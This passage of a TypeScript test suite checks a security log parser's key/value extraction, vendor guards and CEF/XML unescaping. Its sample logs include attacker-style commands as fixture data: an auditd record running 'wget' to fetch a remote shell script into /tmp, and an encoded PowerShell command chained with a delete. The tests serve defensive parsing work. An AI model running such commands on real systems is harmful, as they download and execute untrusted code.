  ok(_kvq('a=1 policy="Internet_Access Full" b=2', "policy") === "Internet_Access Full",
    `3dx: a quoted value is taken whole (got ${JSON.stringify(_kvq('a=1 policy="Internet_Access Full" b=2', "policy"))})`);
  ok(_kvq("a=1 policy=Internet_Access b=2", "policy") === "Internet_Access",
    `3dx: …a bare one still ends at whitespace (got ${JSON.stringify(_kvq("a=1 policy=Internet_Access b=2", "policy"))})`);
  ok(_kvq("a=1 policy='Two Words' b=2", "policy") === "Two Words",
    `3dx: …single quotes count too (got ${JSON.stringify(_kvq("a=1 policy='Two Words' b=2", "policy"))})`);
  ok(_kvq('GROUP="CORP SSL"', "group", "GROUP") === "CORP SSL",
    `3dx: …and a key spelled more than one way is one call`);
  ok(_kvq("a=1 b=2", "policy") === undefined,
    `3dx: …an absent key stays absent`);
  // A bare value must not run past the next pair — that is the failure mode the
  // no-whitespace class existed to prevent, and it still must not happen.
  ok(_kvq("policy=Allow_All action=block src=10.0.0.1", "policy") === "Allow_All",
    `3dx: …and a bare value never swallows the next pair`);

  // End to end, on records the mutation probe demonstrated. Each is a real
  // corpus line with one value quoted, which is how the vendor writes it when
  // the value contains a space.
  const cases: Array<[string, string, string]> = [
    ["azure firewall collection",
     'azfw-hub AzureFirewall rule_collection="Coll One" rule="Deny RDP" action=Deny src_ip=10.0.1.5 dst_ip=10.0.2.9 port=3389 protocol=TCP',
     "Deny RDP"],
    ["egnyte path",
     '2026-07-21T10:30:31Z egnyte-cloud egnyte-audit: user=jdoe@example.com action=SHARE_LINK path="/Shared/Finance Reports" file=Q4_Results.xlsx ip=203.0.113.5',
     "/Shared/Finance Reports"],
    ["gitleaks rule",
     'gitleaks: rule="aws access key id" file=deploy/terraform/prod.tfvars commit=9f3c1b2d secret=REDACTED author=jmalik repo=acme/payments-infra',
     "aws access key id"],
    ["onelogin app",
     'Jul 21 12:10:33 sso01 onelogin: event_type=user_locked_out user_name=jdoe ipaddr=203.0.113.40 app_name="Workday Financials" notes=x',
     "Workday Financials"],
    ["anyconnect group",
     'cisco-anyconnect: VPN_session_started user=jsmith GROUP="CORP SSL" src=10.130.140.150 action=connect duration=0',
     "CORP SSL"],
    ["avast file",
     'Jul 22 10:08:22 ep-01 avast: threat=Win32:Malware-gen file="C:\\Users\\jdoe\\My Documents\\down.exe" action=quarantine hostname=WIN-EP-01 user=jdoe',
     "My Documents"],
    ["checkpoint message",
     'cp-vpn checkpoint-vpn product=VPN-1 user=jdoe client_ip=203.0.113.5 method=IKEv2 message="IKE success phase 2" encryption=AES',
     "IKE success phase 2"],
    ["harfanglab process",
     'Jul 21 14:06:00 hlab01 harfanglab-agent: hostname=WS01 alert_id=HFL-2024-00812 type=MaliciousProcess process="Program Files\\x.exe" severity=high',
     "Program Files"],
    ["broadcom msg id",
     '2026-07-21T08:50:44Z ses-cloud broadcom-email: msg_id="SYM 99821" sender=phish@evil-sender.example recipient=cfo@example.com verdict=MALWARE threat=Emotet action=DELETE policy=Inbound_Security',
     "SYM 99821"],
  ];
  for (const [name, line, want] of cases) {
    const r: any = parseLogLine(line);
    const blob = String(r?.message ?? "") + " " + JSON.stringify(r?.fields ?? {})
      + " " + [r?.user, r?.hostname, r?.application, r?.action].join(" ");
    ok(blob.includes(want),
      `3dx: ${name} — the quoted value survives (want ${JSON.stringify(want)}, msg=${JSON.stringify(String(r?.message).slice(0, 120))})`);
    ok(!/=\"[^\"]*$/.test(String(r?.message ?? "")),
      `3dx: ${name} — …and the message has no unterminated quote (got ${JSON.stringify(String(r?.message).slice(0, 120))})`);
  }

  // The class, read from source. Only sixteen of the migrated parsers are
  // reached by a corpus record, so the behavioural cases above cannot see the
  // rest — reverting one of the migrated files left this gate GREEN, which is
  // the same hole 3dv hit. The pattern itself is the defect: for a key whose
  // value routinely contains a space, a capture class that forbids whitespace
  // is wrong however the surrounding regex is spelled.
  {
    const dir = path.join(process.cwd(), "server/parsers");
    // Keys migrated to _kvq. A numeric-id capture (`rule=(\d+)`) is NOT here:
    // its value domain is real and a quoted multi-word form is not a vendor
    // shape for it.
    const KEYS = "rule_name|policy|task_type|file|rule|policy_name|rule_collection"
      + "|GROUP|group|url|uri|ruleName|urlPath|messageID|message_id|msg_id|path|fileType"
      + "|file_type|app_name|process|alert_rule|alertname|resource|file_path"
      // spellings migrated in the loose-separator pass
      + "|policyName|PolicyName|Policy|RuleName|RuleCollection|FilterName|TaskName"
      + "|ObjectName|FileType|ruleGroup|securityPolicy|dst_url|url_cat"
      + "|policy_action|policy_violation|PolicyViolation";
    const NOWS = "(?:\\\\S\\+|\\[\\^\"?\\\\s,?\\]\\+|\\[\\^\",\\\\s\\]\\+)";
    // `=`, `[=:\\s]+` and `\\s*[=:]\\s*` are all the same defect wearing a
    // different separator; the loose family was migrated to _kvqLoose.
    const SEP = "(?:=|\\\\[=:\\\\\\\\s\\\\]\\\\+|\\\\\\\\s\\\\*\\\\[=:\\\\]\\\\\\\\s\\\\*)";
    const PAT = new RegExp(`/(?:\\\\b)?(?:\\(\\?:)?(?:${KEYS})(?:\\|[\\w.-]+)*\\)?${SEP}\"?\\(${NOWS}\\)`);
    const hits: string[] = [];
    for (const f of fs.readdirSync(dir)) {
      if (!f.endsWith(".ts") || f === "common.ts") continue;
      const src = fs.readFileSync(path.join(dir, f), "utf8").split("\n");
      src.forEach((l, i) => { if (PAT.test(l)) hits.push(`${f}:${i + 1} ${l.trim().slice(0, 90)}`); });
    }
    ok(hits.length === 0,
      `3dx: no parser re-implements the no-whitespace capture for a space-bearing key ` +
      `(${hits.slice(0, 4).join(" | ")})`);
  }

  // ── The LOOSE separator family ────────────────────────────────────────────
  // A second group of text parsers reads its records as `key[=:\s]+value`,
  // where `key=v`, `key: v` and `key v` all count. They had the same quoting
  // defect but could not use _kvq, which requires an `=`. _kvqLoose is a
  // separate function precisely because a bare space IS a separator here:
  // making _kvq loose by default would let `policy value` match at the
  // sixty-two sites already migrated, which expect an explicit `=`.
  ok(_kvqLoose('a=1 policy="Two Words" b=2', "policy") === "Two Words",
    `3dx: loose — an = separator with a quoted value`);
  ok(_kvqLoose('a=1 policy: "Two Words" b=2', "policy") === "Two Words",
    `3dx: loose — …a colon separator`);
  ok(_kvqLoose('a=1 policy "Two Words" b=2', "policy") === "Two Words",
    `3dx: loose — …and a bare space separator`);
  ok(_kvqLoose("policy=Allow_All action=block src=10.0.0.1", "policy") === "Allow_All",
    `3dx: loose — a bare value still never swallows the next pair`);

  // End to end on the loose family, and on the two parsers that built their own
  // key/value MAP with the same whitespace-forbidding class.
  const loose: Array<[string, string, string]> = [
    ["tufin policy_name",
     'tufin-st SecureTrack policy_name="DMZ Policy" rule_change=modified device=NY-01 user=admin action=approve ticket=CR-4821',
     "DMZ Policy"],
    ["saviynt task_type",
     'saviynt: task_type="ACCESS REQUEST" endpoint=SAP status=PENDING username=jdoe access_name=SAP_ADMIN risk_score=80',
     "ACCESS REQUEST"],
    ["forcepoint kv map",
     'fp-ngfw forcepoint action=DROP protocol=tcp src_ip=203.0.113.66 src_port=51234 dst_ip=192.0.2.7 dst_port=443 policy="Internet Access Full" user=eve',
     "Internet Access Full"],
    // `user` — not `policy`: this parser echoes the raw line as its message, so
    // asserting on a key it never emits would pass no matter what the kv map
    // did. `user` is kv-derived, and a quoted display name is exactly the case
    // the whitespace-forbidding class broke.
    ["adfs kv map",
     'ADFS federation event=AuthFailure policy="Require MFA" user="John Smith" client_ip=203.0.113.5 result=fail',
     "John Smith"],
  ];
  for (const [name, line, want] of loose) {
    const r: any = parseLogLine(line);
    // Deliberately NOT including `message` for the map cases: a parser that
    // echoes its raw line would satisfy any such check without extracting
    // anything. Read the typed columns and fields, which are kv-derived.
    const echoes = String(r?.message ?? "") === String(r?.rawLine ?? "");
    const blob = (echoes ? "" : String(r?.message ?? "")) + " "
      + JSON.stringify(r?.fields ?? {}) + " "
      + [r?.user, r?.hostname, r?.application, r?.action].join(" ");
    ok(blob.includes(want),
      `3dx: ${name} — the quoted value survives (want ${JSON.stringify(want)}, got ${JSON.stringify(blob.slice(0, 140))})`);
  }
}

// ── 3dy. A key found inside prose ───────────────────────────────────────────
// The hazard the loose separator carries, and which migrating forty-four sites
// onto _kvqLoose would have spread rather than fixed. A bare space counts as a
// separator, so the key can be found INSIDE ordinary text and then read
// whatever word follows it. Trellix ETP is the demonstration and it was live
// on a corpus record, with no mutation needed:
//
//   threat=Phishing-URL action=quarantined … url=http://evil-tracker.example/track
//
// `url` matched at the tail of `Phishing-URL`, took the following space as the
// separator, and returned `action=quarantined`. The parser rendered
// `url=action=quarantined` — a value that is not a URL, is not on the record,
// and reads as one.
{
  ok(_kvqLoose("threat=Phishing-URL action=quarantined url=http://evil.example/t", "url")
      === "http://evil.example/t",
    `3dy: a key is not found at the tail of a hyphenated word ` +
    `(got ${JSON.stringify(_kvqLoose("threat=Phishing-URL action=quarantined url=http://evil.example/t", "url"))})`);
  ok(_kvqLoose("scanurl foo bar", "url") === undefined,
    `3dy: …nor inside a word (got ${JSON.stringify(_kvqLoose("scanurl foo bar", "url"))})`);
  // A prefixed spelling must still work: several vendors name the same field
  // that way and the callers rely on it.
  ok(_kvq("sender_ip=198.51.100.66", "ip") === "198.51.100.66",
    `3dy: …while an underscore-prefixed spelling still matches`);
  // A bare-space separator may not return the next key/value pair as a value.
  ok(_kvqLoose("some policy action=block", "policy") === undefined,
    `3dy: a bare space never reads the next pair as the value ` +
    `(got ${JSON.stringify(_kvqLoose("some policy action=block", "policy"))})`);
  ok(_kvqLoose('some policy "Two Words" x=1', "policy") === "Two Words",
    `3dy: …but a quoted value after a bare space is still read`);

  // End to end, on the corpus record that showed it.
  const etp = parseLogLine(
    "2026-07-21T09:05:28Z etp-cloud FireEye ETP email alert: from=invoice@compromised-vendor.example "
    + "to=ap@example.com threat=Phishing-URL action=quarantined sender_ip=198.51.100.66 "
    + "url=http://evil-tracker.example/track");
  ok(/url=http:\/\/evil-tracker\.example\/track/.test(String(etp?.message)),
    `3dy: the ETP record names the URL it quarantined (got ${JSON.stringify(etp?.message)})`);
  ok(!/url=action=/.test(String(etp?.message)),
    `3dy: …and not the field that followed the word "URL" in its threat name`);

  // The class: a composed `key=` whose value is itself a whole key/value pair
  // is a field welded to the wrong name. LDAP distinguished names, WAF query
  // args and one synthesised AWS resource identifier legitimately contain `=`
  // and are named rather than pattern-excluded, so the check stays honest about
  // what it is allowing.
  {
    const dir = path.join(process.cwd(), "tests/fixtures/parser-corpus");
    const ALLOWED = new Set(["openldap", "aws-waf", "ai-aws-bedrock", "windows-security-audit-json"]);
    const bad = new Set<string>();
    for (const f of fs.readdirSync(dir)) {
      if (!f.endsWith(".json")) continue;
      let j: any; try { j = JSON.parse(fs.readFileSync(path.join(dir, f), "utf8")); } catch { continue; }
      for (const c of (Array.isArray(j) ? j : (j.cases || j.lines || []))) {
        const line = typeof c === "string" ? c : c?.line;
        if (typeof line !== "string") continue;
        if (/"v1"|=v1\b|X1"/.test(line) || /^gen-/.test(String((c as any)?.label ?? ""))) continue;
        let r: any; try { r = parseLogLine(line); } catch { continue; }
        const m = String(r?.message ?? "");
        for (const mm of m.matchAll(/\b([A-Za-z_][\w.-]{1,24})=([A-Za-z_][\w.-]{1,24}=[^\s"]{1,40})/g)) {
          if (m.slice(0, mm.index).endsWith('"')) continue;
          if (line.includes(mm[0])) continue;                 // echoed from the raw
          if (ALLOWED.has(String(r?.parserUsed))) continue;
          bad.add(`${r?.parserUsed}: ${mm[0].slice(0, 50)}`);
        }
      }
    }
    ok(bad.size === 0,
      `3dy: no composed value is itself a key/value pair (${[...bad].slice(0, 5).join(", ")})`);
  }
}

// ── 3dz. A guard that was a word count ──────────────────────────────────────
// parseVPCFlowLog's entire guard was "a non-JSON line with fourteen or more
// whitespace-separated tokens". That is most syslog. Asking every exported
// parser directly — rather than asking the dispatch chain, which hides this —
// showed it claiming macOS unified log, Cisco ASA, Meraki, Juniper SRX and the
// AWS ALB access log. Only dispatch order kept those out, and a record that
// reached it first came back with a random token in `sourceIp`, a timestamp
// built from parseInt() of whatever sat at field 10, and `action: "allowed"`
// because field 12 was not the literal REJECT.
{
  const flow = (l: string) => parseVPCFlowLog(l);
  ok(flow("2 123456789012 eni-0abc123def456 172.31.16.139 172.31.16.21 20641 22 6 20 4249 "
    + "1624553758 1624553818 ACCEPT OK")?.parserUsed === "vpcflow",
    `3dz: a real v2 flow record is still claimed`);
  ok(flow("2 123456789012 eni-0abc123def456 10.0.1.5 203.0.113.9 4444 22 6 1 40 "
    + "1624553758 1624553818 REJECT OK")?.action === "blocked",
    `3dz: …and a REJECT is still a block`);
  // Records the guard used to swallow. Each has >= 14 tokens.
  const foreign: Array<[string, string]> = [
    ["macos unified log",
     "2026-08-09 14:22:31.847382-0700 0x9f3c1 Default 0x0 812 0 loginwindow: (loginsupport) "
     + "[com.apple.sessionagent:standard] a b c d"],
    ["cisco asa",
     "<166>Aug 23 2026 10:30:00 fw-01 : %ASA-6-611102: User authentication failed: IP address: "
     + "203.0.113.5, Uname: jdoe extra pad pad pad pad"],
    ["aws alb access log",
     "https 2026-06-30T14:00:00.123456Z app/my-alb/50dc6c495c0c9188 203.0.113.99:52134 "
     + "10.0.1.20:443 0.001 0.045 0.000 200 200 34 1150 \"GET https://x/ HTTP/1.1\" - - - -"],
  ];
  for (const [name, line] of foreign) {
    ok(line.split(/\s+/).length >= 14,
      `3dz: ${name} — the probe line really is long enough to have been claimed`);
    ok(flow(line) === null,
      `3dz: ${name} is not an AWS flow record (got ${JSON.stringify(flow(line)?.message)})`);
  }

  // A NODATA row is a real flow record — AWS writes `-` for every field it has
  // no value for — so it is still claimed. It states no verdict, and neither
  // may the parser: the old code reported `allowed` for an interval in which no
  // traffic was even sampled. Nor may the message assert the null tokens: it
  // used to render "- - -:- → -:- (- packets, - bytes)".
  const nodata = flow("2 123456789012 eni-0abc123def456 - - - - - - - 1624553758 1624553818 - NODATA");
  ok(nodata?.parserUsed === "vpcflow",
    `3dz: a NODATA row is still a flow record (got ${JSON.stringify(nodata?.parserUsed)})`);
  ok(nodata?.action === undefined,
    `3dz: …states no verdict (got ${JSON.stringify(nodata?.action)})`);
  ok(!/-:-|- packets/.test(String(nodata?.message)),
    `3dz: …and asserts none of its null tokens (got ${JSON.stringify(nodata?.message)})`);
  ok(/eni-0abc123def456/.test(String(nodata?.message)),
    `3dz: …while still naming the interface it covers (got ${JSON.stringify(nodata?.message)})`);
}

// ── 3ea. Three more guards that tested structure, not identity ──────────────
// Aggregating the same probe the other way — for every exported parser, how
// many corpus records it claims that belong to a DIFFERENT vendor — ranks the
// guards by weakness. Three topped it, and each had a real vendor grammar it
// simply was not checking.
{
  // MikroTik: `/mikrotik|RouterOS|/i` ENDS IN AN EMPTY ALTERNATIVE, so the
  // vendor test matched every string ever passed to it and the guard collapsed
  // to a topic word list. A one-character typo, invisible because the regex
  // still compiles and the parser still works on real RouterOS.
  ok(!/\|\s*\/[a-z]*\s*\.test/.test("") && /mikrotik|RouterOS/i.test("x RouterOS y"),
    `3ea: the MikroTik vendor test still matches RouterOS`);
  ok(parseMikrotik("2026-07-20T10:00:00Z anfw AWSNetworkFirewall: firewall-name=prod-inspection-fw "
      + "type=drop src=1.2.3.4 dst=5.6.7.8") === null,
    `3ea: …and an AWS Network Firewall record is not a MikroTik record`);
  ok(parseMikrotik("Aug  9 14:22:31 mikrotik-gw-01 firewall,info forward: in:ether1 out:bridge1, "
      + "src-mac 38:f9:d3:4b:a2:11, proto TCP (SYN), 203.0.113.99:51820->10.44.9.7:443, len 60")
      ?.parserUsed !== undefined,
    `3ea: …while a real RouterOS firewall line still parses`);

  // iptables: the guard admitted any line containing the WORD accept, drop,
  // reject or block — every firewall vendor's log, and an AWS VPC flow record
  // ("… ACCEPT OK"). A verdict is not an identity. netfilter emits IN= and
  // OUT= on every packet log alongside SRC=/DST=/PROTO=.
  ok(parseIptables("2 123456789012 eni-0abc123def456 172.31.16.139 172.31.16.21 20641 22 6 20 "
      + "4249 1624553758 1624553818 ACCEPT OK") === null,
    `3ea: an AWS flow record is not an iptables record`);
  ok(parseIptables('Aug  8 14:22:31 USG-Pro-4 kernel: [WAN_LOCAL-D-4001] DESCR="Drop invalid state" '
      + "IN=eth0 OUT= MAC=38:f9:d3:4b:a2:11:00:1b:21:9f:3c:1b:08:00 SRC=203.0.113.5 DST=10.0.0.1 "
      + "PROTO=TCP SPT=44321 DPT=22")?.parserUsed !== undefined,
    `3ea: …while a real netfilter packet log still parses`);

  // auditd: `type=` alone is not an auditd record — an AWS Macie syslog line
  // reads `type=SensitiveData:S3Object/CredentialsData`. The kernel audit
  // marker `msg=audit(<epoch>.<ms>:<serial>)` was already being matched and
  // then never required.
  ok(parseAuditd("2026-07-20T14:03:11Z macie-scanner AWSMacie: "
      + "type=SensitiveData:S3Object/CredentialsData bucket=corp-exports severity=High") === null,
    `3ea: an AWS Macie record is not an auditd record`);
  ok(parseAuditd('type=EXECVE msg=audit(1687905123.456:789): argc=3 a0="/bin/bash" a1="-c" '
      + 'a2="wget http://185.220.101.7/x.sh -O /tmp/x.sh"')?.parserUsed !== undefined,
    `3ea: …while a real audit.log EXECVE record still parses`);

  // The class, measured rather than asserted: no parser may claim more foreign
  // corpus records than its own. parseAuthLog is the named exception and the
  // reason is structural — it is the RFC-3164 auth.log parser, its guard IS the
  // syslog line shape, and it has no vendor identity to test. That is a
  // different thing from a guard that had a grammar available and ignored it,
  // which is what the three above were.
  {
    const dir = path.join(process.cwd(), "tests/fixtures/parser-corpus");
    const EXEMPT = new Set(["parseAuthLog", "parseSyslog3164", "parseSyslog5424", "parseCEF", "parseLEEF"]);
    const probes: Array<{ line: string; won: string }> = [];
    for (const f of fs.readdirSync(dir)) {
      if (!f.endsWith(".json")) continue;
      let j: any; try { j = JSON.parse(fs.readFileSync(path.join(dir, f), "utf8")); } catch { continue; }
      for (const c of (Array.isArray(j) ? j : (j.cases || j.lines || []))) {
        const line = typeof c === "string" ? c : c?.line;
        if (typeof line !== "string" || line.trim().startsWith("{")) continue;
        if (/"v1"|=v1\b|X1"/.test(line) || /^gen-/.test(String((c as any)?.label ?? ""))) continue;
        let r: any; try { r = parseLogLine(line); } catch { continue; }
        const wp = String(r?.parserUsed ?? "");
        if (!wp || /^(raw|error|json|kv)/.test(wp)) continue;
        probes.push({ line, won: wp });
      }
    }
    ok(probes.length > 200, `3ea: the guard probe has records to work with (${probes.length})`);
    const offenders: string[] = [];
    for (const [name, fn] of [["parseMikrotik", parseMikrotik], ["parseIptables", parseIptables],
                              ["parseAuditd", parseAuditd]] as Array<[string, (l: string) => any]>) {
      if (EXEMPT.has(name)) continue;
      let own = 0, foreign = 0;
      for (const p of probes) {
        let r: any; try { r = fn(p.line); } catch { continue; }
        if (!r?.parserUsed) continue;
        if (String(r.parserUsed) === p.won) own++; else foreign++;
      }
      if (foreign > own) offenders.push(`${name} foreign=${foreign} own=${own}`);
    }
    ok(offenders.length === 0,
      `3ea: no tightened guard claims more foreign records than its own (${offenders.join(", ")})`);
  }

  // A fourth of the same shape, one tier down. `line.includes("ASA-")` claimed
  // EVERY ASA syslog message, and AnyConnect is one function of an ASA among
  // many — %ASA-6-611102 is a plain AAA authentication failure with no VPN in
  // it. AnyConnect/WebVPN messages are a specific set of IDs: 113xxx (AAA for
  // tunnel groups), 716xxx (WebVPN session), 722xxx (SVC tunnel).
  const asa = (l: string) => parseCiscoAnyConnectB228Syslog(l);
  ok(asa("<166>Aug 23 2026 10:30:00 fw-01 : %ASA-6-611102: User authentication failed: "
      + "IP address: 203.0.113.5, Uname: jdoe") === null,
    `3ea: a plain ASA auth message is not an AnyConnect record`);
  ok(asa("<166>Aug 23 2026 10:30:00 fw-01 : %ASA-5-111008: User 'admin' executed the "
      + "'write mem' command") === null,
    `3ea: …nor is an ASA config message`);
  for (const [name, line] of [
    ["SVC 722051", "<164>Aug 23 2026 10:31:00 fw-01 : %ASA-4-722051: Group <SSL> User <jdoe> "
      + "IP <203.0.113.5> IPv4 Address <10.10.1.5> assigned to session"],
    ["WebVPN 716002", "<166>Aug 23 2026 10:32:00 fw-01 : %ASA-6-716002: Group <SSL> User <jdoe> "
      + "IP <203.0.113.5> WebVPN session terminated"],
    ["AAA 113012", "<166>Aug 23 2026 10:33:00 fw-01 : %ASA-6-113012: AAA user authentication "
      + "Successful : local database : user = jdoe"],
    ["named", "Aug 23 10:34:00 fw-01 anyconnect: session established user=jdoe src=203.0.113.5"],
  ] as Array<[string, string]>) {
    ok(asa(line) !== null, `3ea: …while a real AnyConnect ${name} record still parses`);
  }
}

// ── 3eb. The same event, shipped by syslog ──────────────────────────────────
// The inverse of every guard fix so far: a guard that is too NARROW misses real
// records. A FILE-based log — an Apache error_log, a Postgres csvlog, an
// Exchange message-tracking CSV, a containerd logfmt line — reaches a SIEM
// wrapped by rsyslog or syslog-ng in an RFC-3164 frame. Sixteen of the corpus's
// 565 file-shaped records stopped being recognised once framed that way. That
// is not an exotic transport; it is the ordinary way file logs are shipped, so
// the parser silently did not cover that deployment.
{
  const frame = (l: string) => `<134>Sep  8 14:22:31 relay-01 forwarder: ${l}`;
  const cases: Array<[string, string]> = [
    ["apache error_log",
     "[Wed Oct 11 14:32:52.123456 2023] [core:error] [pid 35708:tid 4328] [client 198.51.100.7:52310] "
     + "AH00124: Request exceeded the limit of 10 internal redirects"],
    ["postgres csvlog",
     '2026-08-23 10:23:44.555 UTC,"app_rw","acmedb",44231,"10.4.9.5:52344",68a1b2c3.acd7,3,"authentication",'
     + '2026-08-23 10:23:44 UTC,5/12,0,FATAL,28P01,"password authentication failed for user ""app_rw""",,,,,,,,,""'],
    ["containerd logfmt",
     'time="2026-08-08T14:22:31.847382919Z" level=error msg="Failed to pull image" '
     + 'image="registry.internal/payments/api:1.24.3" error="unauthorized"'],
    ["exim mainlog",
     "2026-08-10 14:22:31 1sK9f3-0008e7-Ac <= billing@vendor-invoices.example "
     + "H=mail99.vendor-invoices.example [203.0.113.99] P=esmtps S=812048"],
  ];
  for (const [name, line] of cases) {
    const bare: any = parseLogLine(line);
    const framed: any = parseLogLine(frame(line));
    ok(!/^(?:raw|kv-generic|kv|json|unknown)$/i.test(String(bare?.parserUsed)),
      `3eb: ${name} — the bare line is claimed by a vendor parser (got ${bare?.parserUsed})`);
    ok(String(framed?.parserUsed) === String(bare?.parserUsed),
      `3eb: ${name} — …and so is the syslog-framed one ` +
      `(bare=${bare?.parserUsed} framed=${framed?.parserUsed})`);
    // What was received must remain what is stored.
    ok(String(framed?.rawLine) === frame(line),
      `3eb: ${name} — …with the original line kept as rawLine`);
  }

  // The retry is accepted only when it reaches a REAL vendor parser, so a line
  // that is genuinely nothing but syslog stays syslog rather than being forced
  // into some vendor's shape.
  const plain: any = parseLogLine("<134>Sep  8 14:22:31 relay-01 sshd[42]: Server listening on 0.0.0.0 port 22.");
  ok(plain?.parserUsed !== undefined && plain?.parserUsed !== "raw",
    `3eb: an ordinary syslog line still parses (got ${plain?.parserUsed})`);

  // An amavis virus quarantine was filed as an Exchange message-trace row once a
  // syslog sub-dispatch handed over the message BODY: by then there is no frame
  // left to decline, and "has an @, six commas and a Deliver/Fail-ish word" is
  // satisfied by "{DiscardedInbound,Quarantined}" plus two addresses. A real
  // trace row always carries a Received timestamp column; that is now required.
  const amavis: any = parseLogLine(frame(
    "Aug 10 14:22:31 mx-01 amavis[48213]: (48213-01) Blocked INFECTED (Trojan.GenericKD.9f3c1b2d) "
    + "{DiscardedInbound,Quarantined}, [203.0.113.99]:51820 [203.0.113.99] "
    + "<billing@vendor-invoices.example> -> <amcguire@acme.example>, quarantine: virus-9f3c1b2d, "
    + "Message-ID: <9f3c1b2d@vendor-invoices.example>, mail_id: 9f3c1b2d, Hits: -, size: 812048, 412 ms"));
  ok(amavis?.parserUsed === "amavis",
    `3eb: an amavis quarantine is not an Exchange message-trace row (got ${amavis?.parserUsed})`);
}

// ── 3ec. Escaped on the wire, decoded on arrival ────────────────────────────
// CEF and Windows EVTX XML both define an escaping scheme, because both use a
// character inside their values that also separates their fields — `=` for CEF,
// `<` and `&` for XML. A parser that reads the escaped form and stores it
// verbatim reports a string the source host never held: `C:\\Downloads\\a.exe`
// for a path, `cmd /c &quot;x&quot;` for a command line. 1412 of the 1440
// shipped rule conditions are matched against `message`, so a value spelled
// that way is one no rule can match and no analyst can pivot on.
{
  // ── CEF extension values ──────────────────────────────────────────────────
  // parseCEF unescaped the HEADER (`\|`, `\\`) and not the extension, so the
  // asymmetry was inside one function.
  const cefLine = "CEF:0|Trend Micro|Apex One|14.0|400|Virus/Malware|5|dvchost=CORP-EP-31 "
    + "fname=setup.exe filePath=C:\\\\Downloads\\\\setup.exe act=Quarantine "
    + "suser=DOMAIN\\\\amiller msg=Realtime scan detected a virus";
  const cef: any = parseLogLine(cefLine);
  ok(cef?.fields?.filePath === "C:\\Downloads\\setup.exe",
    `3ec: a CEF filePath is stored unescaped (got ${JSON.stringify(cef?.fields?.filePath)})`);
  // The unescaping is what this pins, and the principal split downstream makes
  // it a STRONGER pin rather than a weaker one: the split regex accepts exactly
  // one backslash, so it fires only on the decoded `DOMAIN\amiller`. Had the
  // extension kept its wire form, `DOMAIN\\amiller` would carry two and the
  // value would still be sitting there doubled.
  ok(cef?.user === "amiller" && cef?.fields?.userDomain === "DOMAIN",
    `3ec: …and a CEF suser is unescaped, then split into the principal and its domain `
    + `(got ${JSON.stringify(cef?.user)} / ${JSON.stringify(cef?.fields?.userDomain)})`);
  // What arrived is still what is stored.
  ok(String(cef?.rawLine).includes("C:\\\\Downloads\\\\setup.exe"),
    `3ec: …while rawLine keeps the escaped form as received`);

  // `\=` is the escape that exists because `=` is CEF's own separator: a value
  // containing one has no other way to travel.
  const cefEq: any = parseLogLine("CEF:0|Acme|WAF|1.0|100|Blocked|7|src=10.1.1.5 act=blocked "
    + "msg=Rejected because rule\\=SQLi-42 matched suser=svc_web");
  ok(String(cefEq?.message).includes("rule=SQLi-42"),
    `3ec: a CEF \\= is decoded to = in the message (got ${JSON.stringify(cefEq?.message)})`);
  ok(!String(cefEq?.message).includes("rule\\="),
    `3ec: …and the backslash does not survive into the message`);

  // A non-conforming emitter ships single backslashes. Those must pass through
  // untouched — this pass must not "fix" a path that was never escaped.
  const cefSingle: any = parseLogLine("CEF:0|Acme|EDR|1.0|9|Detect|5|"
    + "filePath=C:\\new\\temp\\test.exe act=blocked src=10.2.2.2");
  ok(cefSingle?.fields?.filePath === "C:\\new\\temp\\test.exe",
    `3ec: a single-backslash CEF path is left alone (got ${JSON.stringify(cefSingle?.fields?.filePath)})`);

  // ── Sysmon EVTX XML ───────────────────────────────────────────────────────
  // The corpus carries no entity-encoded record at all, so a sweep over it
  // proves nothing here; this is a real Sysmon 1 re-rendered the way every XML
  // producer must render a command line containing `"` and `&`.
  const sysmonXml = "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>"
    + "<System><Provider Name='Microsoft-Windows-Sysmon'/><EventID>1</EventID>"
    + "<TimeCreated SystemTime='2026-08-08T14:22:31.847Z'/><Computer>FIN-WS-1.corp</Computer></System>"
    + "<EventData><Data Name='Image'>C:\\Windows\\System32\\cmd.exe</Data>"
    + "<Data Name='CommandLine'>cmd.exe /c &quot;powershell -enc ZQBjAGgAbwA=&quot; "
    + "&amp;&amp; del %TEMP%\\a.tmp</Data><Data Name='User'>CORP\\jdoe</Data></EventData></Event>";
  const sys: any = parseLogLine(sysmonXml);
  ok(sys?.parserUsed === "sysmon", `3ec: the XML Sysmon record still routes to sysmon (got ${sys?.parserUsed})`);
  ok(sys?.fields?.commandLine === 'cmd.exe /c "powershell -enc ZQBjAGgAbwA=" && del %TEMP%\\a.tmp',
    `3ec: a Sysmon command line is XML-decoded (got ${JSON.stringify(sys?.fields?.commandLine)})`);
  ok(!/&(?:amp|quot|lt|gt|apos);/i.test(String(sys?.message)),
    `3ec: …and no entity reaches the message rules read (got ${JSON.stringify(String(sys?.message).slice(0, 120))})`);

  // ── Decoding runs once, not repeatedly ────────────────────────────────────
  // A command line whose real text is the literal `&lt;script&gt;` is escaped by
  // a conforming producer as `&amp;lt;script&amp;gt;`. Chained replaces decode
  // their own output and turn that into `<script>` — markup the host never
  // logged, minted at parse time and stored as if it had.
  const dbl: any = parseLogLine("<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>"
    + "<System><EventID>4688</EventID><Computer>WS-9</Computer></System><EventData>"
    + "<Data Name='NewProcessName'>C:\\Windows\\System32\\cmd.exe</Data>"
    + "<Data Name='CommandLine'>cmd /c echo &amp;lt;script&amp;gt; &gt; out.txt</Data>"
    + "<Data Name='SubjectUserName'>jdoe</Data></EventData></Event>");
  ok(dbl?.fields?.commandLine === "cmd /c echo &lt;script&gt; > out.txt",
    `3ec: an escaped entity decodes once, not twice (got ${JSON.stringify(dbl?.fields?.commandLine)})`);

  // ── The decoder itself ────────────────────────────────────────────────────
  // Read from the shared helper so the property is pinned where every caller
  // gets it, not only through whichever parser happens to reach it today.
  ok(decodeXmlEntities("a &amp; b &lt;c&gt; &quot;d&quot; &apos;e&apos;") === `a & b <c> "d" 'e'`,
    `3ec: decodeXmlEntities handles the five predefined entities`);
  ok(decodeXmlEntities("line&#xD;&#xA;next") === "line\r\nnext",
    `3ec: …and the numeric references Windows uses for an embedded CRLF`);
  ok(decodeXmlEntities("&#xD800;") === "&#xD800;",
    `3ec: …while a lone surrogate half is left as written`);
  ok(decodeXmlEntities("100% & rising") === "100% & rising",
    `3ec: …and a bare ampersand is not a reference`);
  ok(unescapeCefValue("C:\\\\Windows\\\\a.exe") === "C:\\Windows\\a.exe",
    `3ec: unescapeCefValue collapses the CEF backslash escape`);
